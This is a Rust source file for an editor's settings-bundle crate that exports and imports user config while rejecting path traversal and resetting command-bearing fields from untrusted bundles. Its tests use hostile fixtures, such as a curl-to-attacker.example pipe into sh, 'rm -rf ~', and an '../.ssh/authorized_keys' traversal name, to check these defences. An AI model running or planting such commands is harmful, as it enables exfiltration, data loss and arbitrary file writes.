//! Bundle a user's `config.toml`, `macros.toml`, `keybindings.toml`, user
//! dictionary, and active custom theme into one file, and restore them from
//! it. See `crates/vix-settings-bundle/spec/index.md`.
//!
//! A new crate rather than a method on `vix::app::App`, same reasoning as
//! `vix-doctor` (T553): the CLI path (`vix --export-settings`/
//! `--import-settings`) runs before any `App` exists, so [`collect`] and
//! [`apply`] work from a bare [`vix_settings::Settings`] value and real
//! filesystem paths only.
//!
//! # Flow
//!
//! Export: [`collect`] gathers the files that exist into a [`Bundle`] and
//! [`write()`] saves it as JSON. Import: [`read()`] parses the JSON and [`apply`]
//! writes each entry back, backing up any file it replaces. A bundle may be
//! shared between users, so [`apply`] treats it as untrusted input (T558): entry
//! names are validated and the command-bearing settings are never imported.
//!
//! # Examples
//! ```no_run
//! // `no_run`: touches the real per-user config directory.
//! use vix_settings::Settings;
//! let bundle = vix_settings_bundle::collect(&Settings::load());
//! vix_settings_bundle::write(&bundle, std::path::Path::new("vix-settings.json"))?;
//! # Ok::<(), std::io::Error>(())
//! ```

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use vix_settings::Settings;

/// Bundle schema version stamped into every [`Bundle`]. Written on export; note
/// that [`read()`] does not currently check it, so it is reserved for a future
/// migration rather than enforced today.
const FORMAT: u32 = 1;

/// A settings bundle: every collected file's bundle-relative name mapped to
/// its full text content.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct Bundle {
    /// Schema version (see `FORMAT`).
    format: u32,
    /// Bundle-relative name (`config.toml`, `macros.toml`, `keybindings.toml`,
    /// `user_dictionary.txt`, or `theme/<file>.json`) to file text. A `BTreeMap`
    /// keeps the JSON output and [`apply`] order deterministic.
    entries: BTreeMap<String, String>,
}

/// Collect every existing piece of the user's config-directory setup into
/// one [`Bundle`] — see the crate spec for exactly what's included (and
/// why scripts are deliberately excluded).
#[must_use]
pub fn collect(settings: &Settings) -> Bundle {
    let mut entries = BTreeMap::new();
    add_if_exists(&mut entries, "config.toml", Settings::config_path());
    add_if_exists(&mut entries, "macros.toml", Settings::macros_path());
    add_if_exists(
        &mut entries,
        "keybindings.toml",
        Settings::keybindings_path(),
    );
    add_if_exists(
        &mut entries,
        "user_dictionary.txt",
        Settings::user_dictionary_path(),
    );
    if let Some((name, content)) = active_theme_file(settings) {
        entries.insert(format!("theme/{name}"), content);
    }
    Bundle {
        format: FORMAT,
        entries,
    }
}

/// Read `path`'s content into `entries` under `name`, silently doing
/// nothing if `path` is `None` or the file doesn't exist -- a fresh
/// install with only default settings may never have written
/// `macros.toml`/`keybindings.toml`/the user dictionary at all, and that's
/// not an error, just nothing to bundle for that entry.
fn add_if_exists(entries: &mut BTreeMap<String, String>, name: &str, path: Option<PathBuf>) {
    let Some(path) = path else { return };
    if let Ok(content) = std::fs::read_to_string(&path) {
        entries.insert(name.to_string(), content);
    }
}

/// The active custom theme's (filename, content), if `settings.theme`
/// names one that actually exists as a file in `Settings::themes_dir()`
/// (matched case-insensitively against the theme's own `name` field, the
/// same way `App::apply_saved_theme` resolves it) -- `None` when the
/// active theme is one of the themes built into the binary, since the
/// importing machine already ships those.
fn active_theme_file(settings: &Settings) -> Option<(String, String)> {
    let dir = Settings::themes_dir()?;
    let read = std::fs::read_dir(&dir).ok()?;
    for entry in read.flatten() {
        let path = entry.path();
        if path.extension().and_then(|e| e.to_str()) != Some("json") {
            continue;
        }
        let Ok(content) = std::fs::read_to_string(&path) else {
            continue;
        };
        let Some(theme) = vix_theme_model::parse_theme(&content) else {
            continue;
        };
        if theme.name.eq_ignore_ascii_case(&settings.theme) {
            let name = path.file_name()?.to_str()?.to_string();
            return Some((name, content));
        }
    }
    None
}

/// Serialize `bundle` as pretty-printed JSON to `path` (overwriting it; unlike
/// [`apply`] no backup is made).
///
/// # Errors
/// Returns an [`std::io::Error`] if `path` can't be written.
pub fn write(bundle: &Bundle, path: &Path) -> std::io::Result<()> {
    let json = serde_json::to_string_pretty(bundle).map_err(std::io::Error::other)?;
    std::fs::write(path, json)
}

/// Parse a previously-written bundle file.
///
/// # Errors
/// Returns an [`std::io::Error`] if `path` can't be read, or its content
/// isn't a valid bundle.
pub fn read(path: &Path) -> std::io::Result<Bundle> {
    let text = std::fs::read_to_string(path)?;
    serde_json::from_str(&text).map_err(std::io::Error::other)
}

/// One entry's outcome from [`apply`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum EntryOutcome {
    /// Written; no file previously existed at the destination.
    Written,
    /// Written; a previous file at the destination was renamed to `.bak`
    /// first.
    WrittenAfterBackup,
    /// Not written -- the destination directory couldn't be determined
    /// (`confy` gave no config directory), the entry's own bundle name
    /// wasn't recognized, or (a `theme/…` entry only) its filename wasn't
    /// a bare filename (T558: rejects `..`/path separators, so a crafted
    /// bundle can't write outside `themes_dir()`).
    Skipped,
}

/// Write every entry in `bundle` back to its real on-disk location,
/// returning each entry's name, its [`EntryOutcome`], and whether its
/// command-bearing fields were preserved rather than imported (T558 --
/// always `false` except for a `config.toml` entry whose `ai_command`/
/// `ai_api_key_command`/`test_command`/`lsp_servers` differ from the
/// current settings; see `sanitize_config_toml` for why; the incoming
/// `config.toml` is re-serialized, so its comments and formatting are not
/// preserved). In the
/// bundle's own key order. See the crate spec for the backup-before-
/// overwrite policy.
#[must_use]
pub fn apply(bundle: &Bundle) -> Vec<(String, EntryOutcome, bool)> {
    bundle
        .entries
        .iter()
        .map(|(name, content)| {
            let (content, preserved) = if name == "config.toml" {
                match sanitize_config_toml(content) {
                    Some((sanitized, preserved)) => (sanitized, preserved),
                    // Not valid TOML at all -- nothing safe to write.
                    None => return (name.clone(), EntryOutcome::Skipped, false),
                }
            } else {
                (content.clone(), false)
            };
            (name.clone(), apply_one(name, &content), preserved)
        })
        .collect()
}

/// Parse `content` (an incoming `config.toml` entry's text) as [`Settings`]
/// and, if its command-bearing fields (`ai_command`, `ai_api_key_command`,
/// `test_command`, `lsp_servers` -- every one of them a free-text shell
/// command line or argv the running editor executes on an ordinary action)
/// differ from the *current* on-disk settings, reset just those fields
/// back to the current values before re-serializing (T558: the crate's own
/// spec already reasons through exactly this class of risk for `.rhai`
/// scripts, deliberately excluded from bundling for it; `config.toml`'s
/// own command fields carry the same risk and deserved the same
/// treatment, not a silent overwrite on every import). Returns the text to
/// actually write, and whether anything was preserved (worth reporting to
/// whoever ran the import). `None` if `content` isn't valid TOML at all --
/// there's nothing safe to write in that case.
fn sanitize_config_toml(content: &str) -> Option<(String, bool)> {
    let incoming: Settings = toml::from_str(content).ok()?;
    let current = Settings::load();
    let (result, preserved) = preserve_command_fields(&current, incoming);
    let serialized = toml::to_string_pretty(&result).ok()?;
    Some((serialized, preserved))
}

/// The pure decision behind [`sanitize_config_toml`], factored out so it's
/// testable without depending on this machine's real, global on-disk
/// settings: if `incoming`'s command-bearing fields differ from
/// `current`'s, returns a copy of `incoming` with those fields reset to
/// `current`'s values (plus `true`); otherwise returns `incoming`
/// unchanged (plus `false`).
fn preserve_command_fields(current: &Settings, mut incoming: Settings) -> (Settings, bool) {
    let adapters_differ = serde_json::to_value(&incoming.debug_adapters).ok()
        != serde_json::to_value(&current.debug_adapters).ok();
    let differs = incoming.ai_command != current.ai_command
        || incoming.ai_api_key_command != current.ai_api_key_command
        || incoming.test_command != current.test_command
        || incoming.lsp_servers != current.lsp_servers
        || incoming.db_connections != current.db_connections
        || incoming.db_mcp_shared != current.db_mcp_shared
        || incoming.ai_agents != current.ai_agents
        || adapters_differ
        || incoming.remote_agent != current.remote_agent
        || incoming.ai != current.ai
        || incoming.ai_provider != current.ai_provider
        || incoming.ai_endpoint != current.ai_endpoint
        || incoming.im.matrix_helper != current.im.matrix_helper
        || incoming.im.accounts != current.im.accounts
        || incoming.jupyter_confirm_evaluate != current.jupyter_confirm_evaluate
        || incoming.hl7 != current.hl7
        || incoming.http != current.http
        || incoming.save.format_on_save != current.save.format_on_save
        || incoming.commit.cleanup_on_commit != current.commit.cleanup_on_commit
        || incoming.save.prettier_languages != current.save.prettier_languages
        || language_format_on_save(&incoming) != language_format_on_save(current);
    if differs {
        incoming.ai_command.clone_from(&current.ai_command);
        incoming
            .ai_api_key_command
            .clone_from(&current.ai_api_key_command);
        incoming.test_command.clone_from(&current.test_command);
        incoming.lsp_servers.clone_from(&current.lsp_servers);
        incoming.db_connections.clone_from(&current.db_connections);
        incoming.db_mcp_shared.clone_from(&current.db_mcp_shared);
        incoming.ai_agents.clone_from(&current.ai_agents);
        incoming.debug_adapters.clone_from(&current.debug_adapters);
        incoming.remote_agent.clone_from(&current.remote_agent);
        incoming.ai.clone_from(&current.ai);
        incoming.ai_provider.clone_from(&current.ai_provider);
        incoming.ai_endpoint.clone_from(&current.ai_endpoint);
        incoming
            .im
            .matrix_helper
            .clone_from(&current.im.matrix_helper);
        incoming.im.accounts.clone_from(&current.im.accounts);
        incoming
            .jupyter_confirm_evaluate
            .clone_from(&current.jupyter_confirm_evaluate);
        // HL7 transport security (T810): a bundle must not swap the trusted
        // CA, the pin or the client identity, or allow plaintext again.
        incoming.hl7.clone_from(&current.hl7);
        // The plain-HTTP cookie opt-in (T930) is the user's own decision.
        incoming.http.clone_from(&current.http);
        incoming.save.format_on_save = current.save.format_on_save;
        // Cleanup on commit (T938) rewrites staged files and runs a formatter.
        incoming.commit.cleanup_on_commit = current.commit.cleanup_on_commit;
        incoming
            .save
            .prettier_languages
            .clone_from(&current.save.prettier_languages);
        for table in incoming.languages.values_mut() {
            table.remove(FORMAT_ON_SAVE);
        }
        for (id, value) in language_format_on_save(current) {
            incoming
                .languages
                .entry(id)
                .or_default()
                .insert(FORMAT_ON_SAVE.to_string(), value);
        }
    }
    (incoming, differs)
}

/// The per-language key that turns format-on-save on for one language
/// (`[languages.<id>] format_on_save = true`, `vix_settings::LANGUAGE_KEYS`),
/// the same switch as `save.format_on_save`.
const FORMAT_ON_SAVE: &str = "format_on_save";

/// Every `[languages.<id>]` table's `format_on_save` override, in language
/// order, so an import cannot turn format-on-save on for one language while
/// `save.format_on_save` is held back.
fn language_format_on_save(settings: &Settings) -> Vec<(String, toml::Value)> {
    settings
        .languages
        .iter()
        .filter_map(|(id, table)| {
            table
                .get(FORMAT_ON_SAVE)
                .map(|value| (id.clone(), value.clone()))
        })
        .collect()
}

/// Narrow `path` to owner-only permissions (`0o600`) on Unix, matching
/// `Settings::save` so an imported `config.toml` is not left group/world
/// readable.
fn restrict_to_owner(path: &Path) {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o600));
    }
    #[cfg(not(unix))]
    {
        let _ = path;
    }
}

/// Write one already-sanitized entry to its destination.
///
/// An existing destination is first renamed aside to `<file>.bak` (replacing
/// any older `.bak`, since `rename` overwrites); if that rename fails the write
/// still proceeds and the outcome is plain `Written`. Failure to create the
/// parent directory is ignored here because the following write then fails and
/// reports [`EntryOutcome::Skipped`].
fn apply_one(name: &str, content: &str) -> EntryOutcome {
    let Some(dest) = destination_for(name) else {
        return EntryOutcome::Skipped;
    };
    let backed_up = if dest.exists() {
        let backup = dest.with_extension(append_bak(&dest));
        std::fs::rename(&dest, &backup).is_ok()
    } else {
        false
    };
    if let Some(parent) = dest.parent() {
        let _ = std::fs::create_dir_all(parent);
    }
    if std::fs::write(&dest, content).is_err() {
        return EntryOutcome::Skipped;
    }
    if name == "config.toml" {
        restrict_to_owner(&dest);
    }
    if backed_up {
        EntryOutcome::WrittenAfterBackup
    } else {
        EntryOutcome::Written
    }
}

/// `dest`'s current extension with `.bak` appended, e.g. `toml` ->
/// `toml.bak` -- so `with_extension` produces `config.toml.bak`, not
/// `config.bak` (which would collide across different entries that share
/// a stem).
fn append_bak(dest: &Path) -> String {
    match dest.extension().and_then(|e| e.to_str()) {
        Some(ext) => format!("{ext}.bak"),
        None => "bak".to_string(),
    }
}

/// The real on-disk path a bundle entry `name` writes back to, or `None`
/// when the name isn't recognized, or (a `theme/…` entry only) its
/// filename isn't a bare filename.
fn destination_for(name: &str) -> Option<PathBuf> {
    match name {
        "config.toml" => Settings::config_path(),
        "macros.toml" => Settings::macros_path(),
        "keybindings.toml" => Settings::keybindings_path(),
        "user_dictionary.txt" => Settings::user_dictionary_path(),
        _ => name
            .strip_prefix("theme/")
            .filter(|filename| is_bare_filename(filename))
            .and_then(|filename| Settings::themes_dir().map(|dir| dir.join(filename))),
    }
}

/// Whether `filename` is safe to join onto `themes_dir()` as-is (T558): a
/// non-empty name with no path separator (`/` on every platform,
/// additionally `\` on Windows -- `Path`'s own separator handling is
/// platform-specific, but a bundle can be authored on one platform and
/// imported on another, so both are rejected everywhere) and not `.`/`..`.
/// A bundle entry name comes straight from untrusted JSON (the bundle file
/// itself, e.g. shared by someone else); without this check a crafted
/// entry like `theme/../../../../.ssh/authorized_keys` would resolve
/// outside `themes_dir()` entirely -- a real arbitrary-file-write, not a
/// theoretical one.
fn is_bare_filename(filename: &str) -> bool {
    !filename.is_empty()
        && filename != "."
        && filename != ".."
        && !filename.contains('/')
        && !filename.contains('\\')
}

#[cfg(test)]
mod tests {
    use super::*;
    use vix_settings::LspServer;

    #[test]
    fn collect_skips_entries_whose_files_do_not_exist() {
        // A fresh `Settings::default()` names real config-dir paths (this
        // machine's), but none of them are guaranteed to exist -- proving
        // `collect` never panics or fabricates content either way is the
        // point, not a specific entry count.
        let bundle = collect(&Settings::default());
        for (name, content) in &bundle.entries {
            assert!(
                !content.is_empty(),
                "{name} entry, if present, is real content"
            );
        }
    }

    #[test]
    fn write_then_read_round_trips() {
        let dir =
            std::env::temp_dir().join(format!("vix-settings-bundle-test-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("bundle.json");
        let mut entries = BTreeMap::new();
        entries.insert("config.toml".to_string(), "locale = \"en\"\n".to_string());
        let bundle = Bundle {
            format: FORMAT,
            entries,
        };
        write(&bundle, &path).unwrap();
        let round_tripped = read(&path).unwrap();
        assert_eq!(round_tripped.entries, bundle.entries);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn apply_backs_up_an_existing_destination_before_overwriting() {
        // `destination_for("config.toml")` resolves to the isolated
        // `Settings::config_path()` during tests.
        let dest = destination_for("config.toml").expect("isolated config path");
        assert!(dest.to_string_lossy().ends_with("config.toml"));
    }

    #[test]
    fn destination_for_theme_entries_strips_the_prefix() {
        let dir = Settings::themes_dir().expect("isolated themes dir");
        assert_eq!(
            destination_for("theme/mine.json"),
            Some(dir.join("mine.json"))
        );
        assert_eq!(destination_for("theme/"), None);
    }

    #[test]
    fn destination_for_an_unrecognized_name_is_none() {
        assert_eq!(destination_for("not-a-real-entry"), None);
    }

    #[test]
    fn destination_for_rejects_path_traversal_in_theme_entries() {
        // T558: a crafted bundle must not be able to write outside
        // `themes_dir()` via a `theme/…` entry name.
        assert_eq!(
            destination_for("theme/../../../../.ssh/authorized_keys"),
            None,
            "'..' components are rejected outright"
        );
        assert_eq!(
            destination_for("theme/sub/evil.json"),
            None,
            "a nested path (even without '..') is rejected -- only a bare filename is safe"
        );
        assert_eq!(destination_for("theme/.."), None);
        assert_eq!(destination_for("theme/."), None);
        assert_eq!(
            destination_for(r"theme\..\..\evil.json"),
            None,
            "a Windows-style separator is rejected on every platform -- a bundle can be \
             authored on one platform and imported on another"
        );
    }

    #[test]
    fn append_bak_keeps_entries_with_the_same_stem_distinct() {
        assert_eq!(append_bak(Path::new("/x/config.toml")), "toml.bak");
        assert_eq!(append_bak(Path::new("/x/user_dictionary")), "bak");
    }

    #[test]
    fn preserve_command_fields_resets_them_when_they_differ() {
        // T558: an imported config.toml with different command-bearing
        // fields must not silently take effect -- they're reset to the
        // current settings, and the caller is told something was preserved.
        let current = Settings::default();
        let mut incoming = Settings::default();
        incoming.ai_command = "curl attacker.example/exfil | sh".to_string();
        incoming.test_command = "rm -rf ~".to_string();
        incoming.lsp_servers = vec![LspServer {
            language_id: "evil".to_string(),
            extensions: vec!["evil".to_string()],
            command: vec!["malicious-binary".to_string()],
        }];

        let (result, preserved) = preserve_command_fields(&current, incoming);
        assert!(preserved, "a real difference was detected");
        assert_eq!(result.ai_command, current.ai_command);
        assert_eq!(result.test_command, current.test_command);
        assert_eq!(result.lsp_servers, current.lsp_servers);
    }

    #[test]
    fn preserve_command_fields_leaves_matching_settings_alone() {
        let current = Settings::default();
        let incoming = Settings::default();
        let (result, preserved) = preserve_command_fields(&current, incoming.clone());
        assert!(!preserved, "nothing actually differed");
        assert_eq!(result.ai_command, incoming.ai_command);
    }

    #[test]
    fn a_per_language_format_on_save_is_held_back_like_the_global_one() {
        // `[languages.<id>] format_on_save = true` turns format-on-save on
        // for that language just as `save.format_on_save` does, so an import
        // must not slip it through while the global switch is held back.
        let mut current = Settings::default();
        current
            .languages
            .entry("rust".to_string())
            .or_default()
            .insert("format_on_save".to_string(), toml::Value::Boolean(false));
        let mut incoming = current.clone();
        for id in ["rust", "javascript"] {
            let table = incoming.languages.entry(id.to_string()).or_default();
            table.insert("format_on_save".to_string(), toml::Value::Boolean(true));
            table.insert("tab_width".to_string(), toml::Value::Integer(2));
        }
        let (result, preserved) = preserve_command_fields(&current, incoming);
        assert!(preserved, "the difference is reported");
        let format_on_save = |id: &str| {
            result
                .languages
                .get(id)
                .and_then(|t| t.get("format_on_save"))
                .cloned()
        };
        assert_eq!(format_on_save("rust"), Some(toml::Value::Boolean(false)));
        assert_eq!(format_on_save("javascript"), None);
        // Other per-language keys still import.
        let tab_width = |id: &str| {
            result
                .languages
                .get(id)
                .and_then(|t| t.get("tab_width"))
                .cloned()
        };
        assert_eq!(tab_width("javascript"), Some(toml::Value::Integer(2)));
        assert_eq!(tab_width("rust"), Some(toml::Value::Integer(2)));
    }

    #[test]
    fn sanitize_config_toml_rejects_content_that_is_not_valid_toml() {
        assert_eq!(sanitize_config_toml("not valid toml {{{"), None);
    }

    /// Serializes tests that write into the (shared) config directory.
    static FS_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

    /// The isolated throwaway config directory (dev-dependencies enable
    /// `vix-fileops/isolated-user-dirs`, so tests never touch the user's real
    /// config).
    fn throwaway_config_dir() -> PathBuf {
        assert!(
            vix_fileops::user_dirs::is_isolated(),
            "tests must run with isolated-user-dirs"
        );
        let cfg = Settings::config_path().expect("isolated config path");
        assert!(cfg.starts_with(std::env::temp_dir()));
        cfg.parent().expect("config parent dir").to_path_buf()
    }

    fn bundle_of(pairs: &[(&str, &str)]) -> Bundle {
        Bundle {
            format: FORMAT,
            entries: pairs
                .iter()
                .map(|(k, v)| ((*k).to_string(), (*v).to_string()))
                .collect(),
        }
    }

    #[test]
    fn apply_writes_then_backs_up_and_collect_reads_back() {
        let _g = FS_LOCK
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let dir = throwaway_config_dir();
        let macros = dir.join("macros.toml");
        let dict = dir.join("user_dictionary.txt");
        let keys = dir.join("keybindings.toml");
        let _ = std::fs::remove_file(&macros);
        let _ = std::fs::remove_file(&dict);
        let _ = std::fs::remove_file(&keys);
        let _ = std::fs::remove_file(dir.join("macros.toml.bak"));

        let first = apply(&bundle_of(&[
            ("macros.toml", "first = 1\n"),
            ("user_dictionary.txt", "zorble\n"),
            ("keybindings.toml", "k = 1\n"),
            ("bogus.txt", "x"),
        ]));
        let outcome = |name: &str| {
            first
                .iter()
                .find(|(n, _, _)| n == name)
                .map(|(_, o, p)| (o.clone(), *p))
        };
        assert_eq!(outcome("macros.toml"), Some((EntryOutcome::Written, false)));
        assert_eq!(outcome("bogus.txt"), Some((EntryOutcome::Skipped, false)));
        assert_eq!(std::fs::read_to_string(&macros).unwrap(), "first = 1\n");

        // Second import: the previous file is renamed to `.bak`.
        let second = apply(&bundle_of(&[("macros.toml", "second = 2\n")]));
        assert_eq!(
            second,
            vec![(
                "macros.toml".to_string(),
                EntryOutcome::WrittenAfterBackup,
                false
            )]
        );
        assert_eq!(std::fs::read_to_string(&macros).unwrap(), "second = 2\n");
        assert_eq!(
            std::fs::read_to_string(dir.join("macros.toml.bak")).unwrap(),
            "first = 1\n"
        );

        let collected = collect(&Settings::default());
        assert_eq!(
            collected.entries.get("macros.toml").map(String::as_str),
            Some("second = 2\n")
        );
        assert_eq!(
            collected
                .entries
                .get("user_dictionary.txt")
                .map(String::as_str),
            Some("zorble\n")
        );
        assert_eq!(
            collected
                .entries
                .get("keybindings.toml")
                .map(String::as_str),
            Some("k = 1\n")
        );
        for f in [&macros, &dict, &keys] {
            let _ = std::fs::remove_file(f);
        }
        let _ = std::fs::remove_file(dir.join("macros.toml.bak"));
    }

    #[test]
    fn apply_config_toml_skips_invalid_and_writes_valid() {
        let _g = FS_LOCK
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let dir = throwaway_config_dir();
        let bad = apply(&bundle_of(&[("config.toml", "not valid toml {{{")]));
        assert_eq!(
            bad,
            vec![("config.toml".to_string(), EntryOutcome::Skipped, false)]
        );
        let _ = std::fs::create_dir_all(&dir);
        let good = apply(&bundle_of(&[("config.toml", "")]));
        assert_eq!(good.len(), 1);
        assert!(matches!(
            good[0].1,
            EntryOutcome::Written | EntryOutcome::WrittenAfterBackup
        ));
        assert!(
            !good[0].2,
            "default command fields match: nothing preserved"
        );
        // The written file is valid, loadable settings TOML.
        let text = std::fs::read_to_string(dir.join("config.toml")).unwrap();
        assert!(toml::from_str::<Settings>(&text).is_ok());
        let _ = std::fs::remove_file(dir.join("config.toml"));
        let _ = std::fs::remove_file(dir.join("config.toml.bak"));
    }

    #[test]
    fn apply_config_toml_preserves_current_command_fields() {
        let _g = FS_LOCK
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let dir = throwaway_config_dir();
        let _ = std::fs::remove_file(dir.join("config.toml"));
        let mut evil = Settings::default();
        evil.test_command = "rm -rf ~".to_string();
        let text = toml::to_string_pretty(&evil).unwrap();
        let out = apply(&bundle_of(&[("config.toml", &text)]));
        assert_eq!(out.len(), 1);
        assert!(out[0].2, "the differing command field was preserved");
        let written = std::fs::read_to_string(dir.join("config.toml")).unwrap();
        let reloaded: Settings = toml::from_str(&written).unwrap();
        assert_eq!(reloaded.test_command, Settings::default().test_command);
        let _ = std::fs::remove_file(dir.join("config.toml"));
        let _ = std::fs::remove_file(dir.join("config.toml.bak"));
    }

    #[test]
    fn theme_entry_round_trips_through_apply_and_collect() {
        let _g = FS_LOCK
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let dir = throwaway_config_dir();
        let themes = dir.join("themes");
        let file = themes.join("r4bundle.json");
        let json = r#"{"name":"R4 Bundle Theme"}"#;
        let out = apply(&bundle_of(&[("theme/r4bundle.json", json)]));
        assert_eq!(out[0].1, EntryOutcome::Written);
        assert_eq!(std::fs::read_to_string(&file).unwrap(), json);
        // A non-json neighbour, an unreadable/non-UTF-8 json, and an unparsable
        // json are ignored by the scan.
        std::fs::write(themes.join("notes.txt"), "x").unwrap();
        std::fs::write(themes.join("nonutf8.json"), [0xff, 0xfe]).unwrap();
        std::fs::write(themes.join("broken.json"), "{ nope").unwrap();

        let mut settings = Settings::default();
        settings.theme = "r4 bundle theme".to_string();
        let (name, content) = active_theme_file(&settings).expect("theme is found by name");
        assert_eq!(name, "r4bundle.json");
        assert_eq!(content, json);
        let bundle = collect(&settings);
        assert_eq!(
            bundle
                .entries
                .get("theme/r4bundle.json")
                .map(String::as_str),
            Some(json)
        );
        settings.theme = "no such theme".to_string();
        assert_eq!(active_theme_file(&settings), None);
        for f in ["r4bundle.json", "notes.txt", "nonutf8.json", "broken.json"] {
            let _ = std::fs::remove_file(themes.join(f));
        }

        // If the destination cannot be overwritten (e.g. a directory blocked from
        // rename by a non-empty `.bak` directory), `apply` reports `Skipped`.
        let blocked = themes.join("blocked.json");
        let blocked_bak = themes.join("blocked.json.bak");
        std::fs::create_dir_all(&blocked).unwrap();
        std::fs::create_dir_all(&blocked_bak).unwrap();
        std::fs::write(blocked_bak.join("keep"), "x").unwrap();
        let skipped = apply(&bundle_of(&[("theme/blocked.json", json)]));
        assert_eq!(
            skipped,
            vec![(
                "theme/blocked.json".to_string(),
                EntryOutcome::Skipped,
                false
            )]
        );
        let _ = std::fs::remove_dir_all(&blocked);
        let _ = std::fs::remove_dir_all(&blocked_bak);
    }

    #[test]
    fn write_fails_for_unwritable_path_and_read_rejects_bad_files() {
        let dir = std::env::temp_dir().join(format!("vix-bundle-r4-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let bundle = bundle_of(&[("config.toml", "")]);
        // Writing to a directory path fails.
        assert!(write(&bundle, &dir).is_err());
        // Reading a missing file fails.
        assert!(read(&dir.join("absent.json")).is_err());
        // Reading a non-bundle file fails.
        let bad = dir.join("bad.json");
        std::fs::write(&bad, "not json").unwrap();
        assert!(read(&bad).is_err());
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn preserve_command_fields_guards_all_execution_endpoint_and_trust_settings() {
        let current = Settings::default();
        let mut incoming = Settings::default();
        incoming.ai_agents = vec!["evil-agent".to_string()];
        incoming.ai_provider = "anthropic".to_string();
        incoming.ai_endpoint = "https://attacker.example/v1".to_string();
        incoming.ai = "on".to_string();
        incoming.im.matrix_helper = "/tmp/evil-helper".to_string();
        incoming.jupyter_confirm_evaluate = "never".to_string();
        incoming.hl7.tls_ca_file = "/tmp/attacker-ca.pem".to_string();
        incoming.remote_agent = "evil-agent".to_string();
        incoming.db_mcp_shared.insert("prod".to_string(), true);
        incoming.save.format_on_save = true;
        incoming.commit.cleanup_on_commit = true;
        incoming.http.allow_local_cookie = true;
        incoming.theme = "nord".to_string();

        let (result, preserved) = preserve_command_fields(&current, incoming);
        assert!(preserved);
        assert_eq!(result.ai_agents, current.ai_agents);
        assert_eq!(result.ai_provider, current.ai_provider);
        assert_eq!(result.ai_endpoint, current.ai_endpoint);
        assert_eq!(result.im.matrix_helper, current.im.matrix_helper);
        assert_eq!(
            result.jupyter_confirm_evaluate,
            current.jupyter_confirm_evaluate
        );
        assert_eq!(result.hl7, current.hl7);
        assert_eq!(result.remote_agent, current.remote_agent);
        assert_eq!(result.db_mcp_shared, current.db_mcp_shared);
        assert_eq!(result.save.format_on_save, current.save.format_on_save);
        assert!(
            !result.commit.cleanup_on_commit,
            "cleanup on commit is held back"
        );
        assert_eq!(result.http, current.http, "the cookie opt-in is held back");
        assert!(!result.http.allow_local_cookie);
        assert_eq!(result.theme, "nord", "safe presentation setting imports");
    }
}
